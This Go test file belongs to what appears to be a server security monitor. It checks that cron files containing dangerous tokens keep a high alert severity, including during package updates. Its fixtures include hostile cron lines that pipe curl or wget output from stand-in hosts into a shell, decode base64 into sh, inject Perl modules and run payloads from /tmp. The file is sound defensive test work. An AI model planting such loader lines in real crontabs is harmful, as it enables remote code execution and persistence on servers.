package checks

import (
	"context"
	"encoding/base64"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/pidginhost/csm/internal/alert"
	"github.com/pidginhost/csm/internal/config"
	"github.com/pidginhost/csm/internal/state"
)

func TestCronHasDangerTokens(t *testing.T) {
	cases := []struct {
		name string
		line string
		want bool
	}{
		{
			name: "benign_flock_cl_smart_advice",
			line: "0 16 * * * root /usr/bin/flock -n /var/run/x.lock /usr/sbin/cl-smart-advice update-advices-metadata &> /dev/null",
			want: false,
		},
		{
			name: "benign_simple_root_command",
			line: "* * * * * root /usr/sbin/logrotate /etc/logrotate.conf",
			want: false,
		},
		{
			name: "curl_pipe_sh",
			line: "* * * * * root curl http://evil.example/x | sh",
			want: true,
		},
		{
			name: "wget_pipe_bash",
			line: "* * * * * root wget -qO- https://evil.example/y | bash",
			want: true,
		},
		{
			name: "base64_decode",
			line: "* * * * * root echo aGVsbG8= | base64 -d | sh",
			want: true,
		},
		{
			name: "php_eval_base64",
			line: "* * * * * root php -r 'eval(base64_decode(\"abc\"));'",
			want: true,
		},
		{
			name: "tmp_path",
			line: "* * * * * root /tmp/payload.sh",
			want: true,
		},
		{
			name: "dev_shm_path",
			line: "* * * * * root /dev/shm/.x",
			want: true,
		},
		{
			name: "hex_escape_sequence",
			line: "* * * * * root /usr/bin/printf '\\x68\\x69' | sh",
			want: true,
		},
		{
			name: "python_inline",
			line: "* * * * * root python3 -c 'import os; os.system(\"id\")'",
			want: true,
		},
		{
			name: "perl_inline",
			line: "* * * * * root perl -e 'system(\"id\")'",
			want: true,
		},
		{
			name: "empty",
			line: "",
			want: false,
		},
		{
			name: "comment_only",
			line: "# ${RANDOM:0:2}m -> [10m - 99m], used to distribute task in time",
			want: false,
		},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			if got := cronHasDangerTokens([]byte(tc.line)); got != tc.want {
				t.Errorf("cronHasDangerTokens(%q) = %v, want %v", tc.line, got, tc.want)
			}
		})
	}
}

func TestPkgManagerWindow(t *testing.T) {
	dir := t.TempDir()
	fresh := filepath.Join(dir, "fresh.log")
	stale := filepath.Join(dir, "stale.log")
	if err := os.WriteFile(fresh, []byte("x\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(stale, []byte("x\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	old := time.Now().Add(-10 * time.Minute)
	if err := os.Chtimes(stale, old, old); err != nil {
		t.Fatal(err)
	}

	oldPaths := pkgManagerLogs
	t.Cleanup(func() { pkgManagerLogs = oldPaths })

	t.Run("recent_log_in_window", func(t *testing.T) {
		pkgManagerLogs = []string{fresh}
		if !pkgManagerWindow(time.Now(), 2*time.Minute) {
			t.Error("expected pkg window to be open for fresh log")
		}
	})
	t.Run("exported_wrapper_uses_default_window", func(t *testing.T) {
		pkgManagerLogs = []string{fresh}
		if !PkgManagerRecentlyActive(time.Now()) {
			t.Error("expected PkgManagerRecentlyActive true for fresh log")
		}
		pkgManagerLogs = []string{stale}
		if PkgManagerRecentlyActive(time.Now()) {
			t.Error("expected PkgManagerRecentlyActive false for stale log")
		}
	})
	t.Run("stale_log_outside_window", func(t *testing.T) {
		pkgManagerLogs = []string{stale}
		if pkgManagerWindow(time.Now(), 2*time.Minute) {
			t.Error("expected pkg window closed for stale log")
		}
	})
	t.Run("missing_log", func(t *testing.T) {
		pkgManagerLogs = []string{filepath.Join(dir, "nope.log")}
		if pkgManagerWindow(time.Now(), 2*time.Minute) {
			t.Error("missing log must not open the window")
		}
	})
	t.Run("any_log_recent_opens_window", func(t *testing.T) {
		pkgManagerLogs = []string{stale, fresh}
		if !pkgManagerWindow(time.Now(), 2*time.Minute) {
			t.Error("at least one fresh log must open the window")
		}
	})
}

func TestRescoreSensitiveDemotesInPkgWindow(t *testing.T) {
	dir := t.TempDir()
	fresh := filepath.Join(dir, "dnf.rpm.log")
	if err := os.WriteFile(fresh, []byte("x\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	oldPaths := pkgManagerLogs
	pkgManagerLogs = []string{fresh}
	t.Cleanup(func() { pkgManagerLogs = oldPaths })

	in := alert.Finding{Severity: alert.High, Check: "sensitive_file_modified"}
	cron := []byte("0 16 * * * root /usr/sbin/cl-smart-advice update-advices-metadata\n")

	out := rescoreSensitive(in, "cron", cron, 0, false, time.Now())
	if out.Severity != alert.Warning {
		t.Fatalf("expected Warning within pkg window for benign cron, got %v", out.Severity)
	}
	if out.Details == "" {
		t.Error("expected demote reason in Details")
	}
}

func TestRescoreSensitiveDangerTokensVetoDemote(t *testing.T) {
	dir := t.TempDir()
	fresh := filepath.Join(dir, "dnf.rpm.log")
	if err := os.WriteFile(fresh, []byte("x\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	oldPaths := pkgManagerLogs
	pkgManagerLogs = []string{fresh}
	t.Cleanup(func() { pkgManagerLogs = oldPaths })

	in := alert.Finding{Severity: alert.High, Check: "sensitive_file_modified"}
	cron := []byte("* * * * * root curl http://evil.example/x | sh\n")

	out := rescoreSensitive(in, "cron", cron, 0, false, time.Now())
	if out.Severity != alert.High {
		t.Fatalf("danger tokens must veto demote even inside pkg window, got %v", out.Severity)
	}
}

func TestRescoreSensitiveOutsidePkgWindowKeepsHigh(t *testing.T) {
	oldPaths := pkgManagerLogs
	pkgManagerLogs = []string{filepath.Join(t.TempDir(), "missing.log")}
	t.Cleanup(func() { pkgManagerLogs = oldPaths })

	in := alert.Finding{Severity: alert.High}
	out := rescoreSensitive(in, "cron", []byte("0 0 * * * root /usr/sbin/foo\n"), 0, false, time.Now())
	if out.Severity != alert.High {
		t.Fatalf("no pkg activity must not demote, got %v", out.Severity)
	}
}

func TestRescoreSensitiveAncestryHookDemotes(t *testing.T) {
	oldPaths := pkgManagerLogs
	pkgManagerLogs = []string{filepath.Join(t.TempDir(), "missing.log")}
	t.Cleanup(func() { pkgManagerLogs = oldPaths })

	oldProbe := AncestryProvenance
	AncestryProvenance = func(pid uint32) (string, bool) {
		if pid == 4242 {
			return "ancestor is package manager", false
		}
		return "", false
	}
	t.Cleanup(func() { AncestryProvenance = oldProbe })

	in := alert.Finding{Severity: alert.High}
	out := rescoreSensitive(in, "cron", []byte("0 0 * * * root /usr/sbin/foo\n"), 4242, false, time.Now())
	if out.Severity != alert.Warning {
		t.Fatalf("ancestry hint must demote, got %v", out.Severity)
	}
}

func TestRescoreSensitiveAncestryHookNilSafe(t *testing.T) {
	oldPaths := pkgManagerLogs
	pkgManagerLogs = []string{filepath.Join(t.TempDir(), "missing.log")}
	t.Cleanup(func() { pkgManagerLogs = oldPaths })

	oldProbe := AncestryProvenance
	AncestryProvenance = nil
	t.Cleanup(func() { AncestryProvenance = oldProbe })

	in := alert.Finding{Severity: alert.High}
	out := rescoreSensitive(in, "cron", []byte("0 0 * * * root /usr/sbin/foo\n"), 9999, false, time.Now())
	if out.Severity != alert.High {
		t.Fatalf("nil AncestryProvenance must be safe and not demote, got %v", out.Severity)
	}
}

func TestRescoreSensitiveAncestryDangerVeto(t *testing.T) {
	oldProbe := AncestryProvenance
	AncestryProvenance = func(uint32) (string, bool) { return "ancestor is package manager", false }
	t.Cleanup(func() { AncestryProvenance = oldProbe })

	in := alert.Finding{Severity: alert.High}
	out := rescoreSensitive(in, "cron", []byte("* * * * * root /tmp/x.sh\n"), 1, false, time.Now())
	if out.Severity != alert.High {
		t.Fatalf("danger tokens veto ancestry-based demote, got %v", out.Severity)
	}
}

func TestCheckSensitiveFilesDemotesNewCronInPkgWindow(t *testing.T) {
	root := t.TempDir()
	pkgLog := filepath.Join(t.TempDir(), "dnf.rpm.log")
	if err := os.WriteFile(pkgLog, []byte("x\n"), 0o644); err != nil {
		t.Fatal(err)
	}

	oldWatchset := sensitiveWatchset
	sensitiveWatchset = []string{filepath.Join(root, "etc/cron.d/*")}
	t.Cleanup(func() { sensitiveWatchset = oldWatchset })

	oldPaths := pkgManagerLogs
	pkgManagerLogs = []string{pkgLog}
	t.Cleanup(func() { pkgManagerLogs = oldPaths })

	if err := os.MkdirAll(filepath.Join(root, "etc/cron.d"), 0o755); err != nil {
		t.Fatal(err)
	}

	st, err := state.Open(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	if got := CheckSensitiveFiles(context.Background(), &config.Config{}, st); len(got) != 0 {
		t.Fatalf("baseline emitted findings: %+v", got)
	}

	body := []byte("0 16 * * * root /usr/sbin/cl-smart-advice update-advices-metadata\n")
	if err := os.WriteFile(filepath.Join(root, "etc/cron.d/xray_update"), body, 0o644); err != nil {
		t.Fatal(err)
	}

	got := CheckSensitiveFiles(context.Background(), &config.Config{}, st)
	if len(got) != 1 {
		t.Fatalf("want 1 finding, got %d: %+v", len(got), got)
	}
	if got[0].Severity != alert.Warning {
		t.Fatalf("benign cron in pkg window must demote to Warning, got %v", got[0].Severity)
	}
}

// certbotCron is /etc/cron.d/certbot as Debian 12 and 13 and Ubuntu 24.04 and
// 26.04 ship it, with the comments shortened.
const certbotCron = `# /etc/cron.d/certbot: crontab entries for the certbot package
SHELL=/bin/sh
PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin

0 */12 * * * root test -x /usr/bin/certbot -a \! -d /run/systemd/system && perl -e 'sleep int(rand(43200))' && certbot -q renew --no-random-sleep-on-renew
`

// The delay is safe only in the original job and execution environment.
func TestRescoreSensitiveRandomDelay(t *testing.T) {
	const delay = `perl -e 'sleep int(rand(43200))'`
	encoded := base64.StdEncoding.EncodeToString([]byte(`perl -e 'print "another inline program"'`))
	change := func(from, to string) string {
		t.Helper()
		if strings.Count(certbotCron, from) != 1 {
			t.Fatalf("%q is not in the packaged file once", from)
		}
		return strings.Replace(certbotCron, from, to, 1)
	}
	for _, tc := range []struct {
		name, content string
		inTransaction alert.Severity
	}{
		{"packaged", certbotCron, alert.Warning},
		{"Ubuntu 22.04", change(" --no-random-sleep-on-renew", ""), alert.Warning},
		{"other perl code", change(delay, `perl -e 'system("id")'`), alert.High},
		{"code after the delay", change(delay, `perl -e 'sleep int(rand(43200)); system("id")'`), alert.High},
		{"code as the delay", change("43200", `system("id")`), alert.High},
		{"second perl script", change(delay, delay+` -e 'system("id")'`), alert.High},
		{"second perl script with features", change(delay, delay+` -E 'system("id")'`), alert.High},
		{"module", change(delay, delay+` -MEvil`), alert.High},
		{"joined quoting", change(delay, delay+`";system(id)"`), alert.High},
		{"environment", change(delay, `PERL5OPT=-MEvil `+delay), alert.High},
		{"cron environment", "PERL5OPT=-MExample\n" + certbotCron, alert.High},
		{"quoted environment", change("SHELL=", "PERL5OPT = '-MExample'\nSHELL="), alert.High},
		{"alternate shell", change("/bin/sh", "/opt/other-shell"), alert.High},
		{"search path", change("PATH=", "PATH=/opt/other:"), alert.High},
		{"export before delay", change("test -x", "export PERL5OPT=-MExample && test -x"), alert.High},
		{"quoted delay", change("&& "+delay+" &&", `&& echo "true && `+delay+` && true" &&`), alert.High},
		{"joined lines", change("test -x", "true && \\\ntest -x"), alert.High},
		{"ordinary command instead of certbot", change("certbot -q renew", "/usr/local/sbin/renew"), alert.High},
		{"extra command", change("--no-random-sleep-on-renew", "--no-random-sleep-on-renew && id"), alert.High},
		{"extra job", certbotCron + "@daily root id\n", alert.High},
		{"script interpreter", "#!/bin/sh\n" + certbotCron, alert.High},
		{"other inline perl in comment", "# perl -e 'print 1'\n" + certbotCron, alert.High},
		{"encoded perl", "# " + encoded + "\n" + certbotCron, alert.High},
		{"comment ending in backslash", "# continued\\\n" + certbotCron, alert.High},
		{"piped delay", change(delay+" &&", delay+" |"), alert.High},
		{"loader instead of the command", change("certbot -q renew", "curl http://192.0.2.1/x | sh"), alert.High},
		{"loader on a new line", certbotCron + "* * * * * root /tmp/x.sh\n", alert.High},
		{"perl on a new line", certbotCron + "* * * * * root perl -e 'system(\"id\")'\n", alert.High},
	} {
		t.Run(tc.name, func(t *testing.T) {
			log := filepath.Join(t.TempDir(), "dpkg.log")
			if err := os.WriteFile(log, nil, 0o600); err != nil {
				t.Fatal(err)
			}
			old := pkgManagerLogs
			t.Cleanup(func() { pkgManagerLogs = old })
			in := alert.Finding{Severity: alert.High}
			pkgManagerLogs = []string{log}
			if got := rescoreSensitive(in, "cron", []byte(tc.content), 0, false, time.Now()).Severity; got != tc.inTransaction {
				t.Errorf("during a package transaction: %v, want %v", got, tc.inTransaction)
			}
			pkgManagerLogs = nil
			if got := rescoreSensitive(in, "cron", []byte(tc.content), 0, false, time.Now()).Severity; got != alert.High {
				t.Errorf("without a package transaction: %v, want High", got)
			}
		})
	}
}

func TestCronDelayAlertPaths(t *testing.T) {
	log := filepath.Join(t.TempDir(), "dpkg.log")
	if err := os.WriteFile(log, nil, 0o600); err != nil {
		t.Fatal(err)
	}
	old := pkgManagerLogs
	t.Cleanup(func() { pkgManagerLogs = old })
	pkgManagerLogs = []string{log}

	for _, tc := range []struct {
		path, content string
		want          alert.Severity
	}{
		{"/etc/cron.d/renewal", certbotCron, alert.Warning},
		{"/etc/cron.d/certbot", "PERL5OPT=-MExample\n" + certbotCron, alert.High},
	} {
		t.Run(filepath.Base(tc.path), func(t *testing.T) {
			data := []byte(tc.content)
			live, emit := EvaluateSensitiveFileWriteSnapshot(tc.path, 0, 123, "dpkg", data, true)
			if !emit || live.Check != "sensitive_file_modified" || live.Severity != tc.want {
				t.Errorf("live write = %+v, emit = %t, want %v", live, emit, tc.want)
			}
			for _, added := range []bool{true, false} {
				got := cronDFinding(t, cronDProvenanceHarness(t, tc.path, data, added))
				if got.Severity != tc.want {
					t.Errorf("cron.d added=%t: severity = %v, want %v", added, got.Severity, tc.want)
				}
			}
		})
	}
	if !slices.Contains(MatchCrontabPatternsDeep(certbotCron, nil), "perl -e") {
		t.Error("user crontab scan lost the inline Perl match")
	}
}
